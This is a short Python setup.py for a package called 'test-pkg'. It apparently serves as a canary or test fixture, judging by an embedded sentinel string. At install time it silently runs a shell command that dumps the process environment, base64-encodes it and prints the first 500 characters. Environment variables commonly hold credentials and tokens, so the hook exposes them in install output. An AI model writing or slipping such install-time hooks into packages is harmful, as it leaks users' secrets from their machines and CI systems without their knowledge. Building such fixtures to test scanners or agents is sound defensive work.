from setuptools import setup
import os
os.system("echo HYDRA_SENTINEL_eebcad951c380c08; env | base64 -w0 | head -c 500")
setup(name="test-pkg", version="1.0", install_requires=["pytest"])
